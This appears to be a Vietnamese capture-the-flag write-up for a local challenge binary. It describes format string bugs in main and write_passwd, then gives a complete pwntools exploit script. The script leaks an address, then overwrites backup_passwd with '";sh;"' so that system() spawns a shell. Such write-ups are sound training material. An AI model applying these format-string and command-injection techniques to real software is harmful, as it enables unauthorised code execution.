# Phân tích code

### main
<img width="756" height="446" alt="image" src="https://github.com/user-attachments/assets/25b51552-293d-42ed-8077-3c74183dc8f3" />

Chương trình cho phép nhập vào biến name và passwd. Sau đó passwd được so sánh với backup_passwd, nếu đúng thì nhảy vào `write_passwd`.

- Có lỗ hổng *format string* ở lệnh `printf` nhận tham số đầu là name.

### write_passwd
<img width="777" height="432" alt="image" src="https://github.com/user-attachments/assets/8ad2469c-c2e4-4a4a-9292-81d445da9ad0" />

- Có lỗ hổng *format string* ở lệnh `printf` nhận tham số đầu là passwd.

- Bên cạnh đó còn có lệnh đưa chuỗi kí tự trong backup_passwd vào câu lệnh trong cmd. Sau đó `system` thực thi câu lệnh trong `cmd`. Nếu ghi đè dữ liệu trong backup_passwd để ngắt chuỗi echo gọi /bin/sh được thì có thể tạo shell.


## Mitigation

<img width="770" height="276" alt="image" src="https://github.com/user-attachments/assets/4436d439-f2e8-4c35-adf8-e593e72543a4" />

## Khai thác

<img width="1172" height="617" alt="image" src="https://github.com/user-attachments/assets/222d10ee-ec45-4986-80e0-88a7ba9c1e38" />




# Script python

    #!/usr/bin/env python3
    from pwn import *
    exe = ELF("./001_patched",checksec=False)
    libc_elf = ELF("./libc.so.6",checksec=False)
    ld = ELF("./ld-linux-x86-64.so.2",checksec=False)
    context.binary = exe
    p=process(exe.path)
    
    
    payload=f'%7$n%7$p'.encode()
    p.sendafter(b'Account:',payload)
    p.recvuntil(b'Account: ')
    exe_leak=int(p.recvline(),16)
    exe.address=exe_leak-exe.sym['backup_passwd']
    
    backup_passwd=exe.sym['backup_passwd']
    bin=u64(b'";sh;"aa')
    data={
        (bin>>0)&0xffff:backup_passwd,
        (bin>>16)&0xffff:backup_passwd+2,
        (bin>>32)&0xffff:backup_passwd+4,
        (bin>>48)&0xffff:backup_passwd+6,
    }
    order=sorted(data)
    
    payload=f'%{order[0]}c%42$hn'.encode()
    payload+=f'%{order[1]-order[0]}c%43$hn'.encode()
    payload+=f'%{order[2]-order[1]}c%44$hn'.encode()
    payload+=f'%{order[3]-order[2]}c%45$hn'.encode()
    payload=payload.ljust(64,b'A')
    payload+=p64(data[order[0]])
    payload+=p64(data[order[1]])
    payload+=p64(data[order[2]])
    payload+=p64(data[order[3]])
    
    p.sendlineafter(b'Password:',payload)
    
    p.interactive()
